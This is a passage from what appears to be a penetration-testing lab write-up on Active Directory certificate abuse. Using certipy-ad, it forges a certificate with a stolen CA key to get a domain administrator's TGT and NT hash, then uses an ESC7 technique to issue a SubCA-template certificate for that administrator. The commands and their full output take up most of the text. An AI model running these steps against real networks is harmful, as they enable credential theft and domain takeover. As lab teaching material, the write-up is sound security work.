* Since we got private key for the ca , we can target a domain administrator
* Since the default administrator account is disabled

![Bloodhound page for domain administrator](<../.gitbook/assets/image 3 (12).png>)

* we use another domain adminstrator account `j.reed_adm`

![Domain Admins](<../.gitbook/assets/image 4 (10).png>)

Domain Admins

* we can get forged certificate using `certipy-ad forge`

```
certipy-ad forge -ca-pfx tri-CA.pfx -upn j.reed_adm@tri.lab -sid S-1-5-21-542797205-3952052766-1175187200-1109 -crl ldap:///
```

```
└─# certipy-ad forge -ca-pfx tri-CA.pfx -upn j.reed_adm@tri.lab -sid S-1-5-21-542797205-3952052766-1175187200-1109 -crl ldap:///
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Saving forged certificate and private key to 'j.reed_adm_forged.pfx'
[*] Wrote forged certificate and private key to 'j.reed_adm_forged.pfx'
```

* we could use `certipy-ad` auth to get `ntlm` hash for `j.reed_adm` user

```
certipy-ad auth -pfx j.reed_adm_forged.pfx -dc-ip 10.1.25.137
```

```
└─# certipy-ad auth -pfx j.reed_adm_forged.pfx -dc-ip 10.1.25.137
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'j.reed_adm@tri.lab'
[*]     SAN URL SID: 'S-1-5-21-542797205-3952052766-1175187200-1109'
[*]     Security Extension SID: 'S-1-5-21-542797205-3952052766-1175187200-1109'
[*] Using principal: 'j.reed_adm@tri.lab'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'j.reed_adm.ccache'
[*] Wrote credential cache to 'j.reed_adm.ccache'
[*] Trying to retrieve NT hash for 'j.reed_adm'
[*] Got hash for 'j.reed_adm@tri.lab': <REDACTED>
```

## ESC 7 (Method - 2)

```
certipy-ad req -u m.pearson@tri.lab -p <REDACTED> -ca tri-CA -template SubCA -upn j.reed_adm@tri.lab -target SWIM-SRV
```

```
└─# certipy-ad req -u m.pearson@tri.lab -p <REDACTED> -ca tri-CA -template SubCA -upn j.reed_adm@tri.lab -target SWIM-SRV
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: SWIM-SRV.
[!] Use -debug to print a stacktrace
[!] DNS resolution failed: The DNS query name does not exist: TRI.LAB.
[!] Use -debug to print a stacktrace
[*] Requesting certificate via RPC
[*] Request ID is 4
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
Would you like to save the private key? (y/N): y
[*] Saving private key to '4.key'
[*] Wrote private key to '4.key'
[-] Failed to request certificate
```

```
└─# certipy-ad ca -u m.pearson -p <REDACTED> -ca tri-CA -issue-request 4 -target SWIM-SRV
```

```
└─# certipy-ad ca -u m.pearson -p <REDACTED> -ca tri-CA -issue-request 4 -target SWIM-SRV
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: SWIM-SRV.
[!] Use -debug to print a stacktrace
[*] Successfully issued certificate request ID 4

```

```
certipy-ad req -u m.pearson@tri.lab -p <REDACTED> -ca tri-CA -retrieve 4 -target SWIM-SRV
```

```
─# certipy-ad req -u m.pearson@tri.lab -p <REDACTED> -ca tri-CA -retrieve 4 -target SWIM-SRV
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: SWIM-SRV.
[!] Use -debug to print a stacktrace
[!] DNS resolution failed: The DNS query name does not exist: TRI.LAB.
[!] Use -debug to print a stacktrace
[*] Retrieving certificate with ID 4
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'j.reed_adm@tri.lab'
[*] Certificate has no object SID
[*] Loaded private key from '4.key'
[*] Saving certificate and private key to 'j.reed_adm.pfx'
[*] Wrote certificate and private key to 'j.reed_adm.pfx'
```

![](<../.gitbook/assets/image 5 (10).png>)
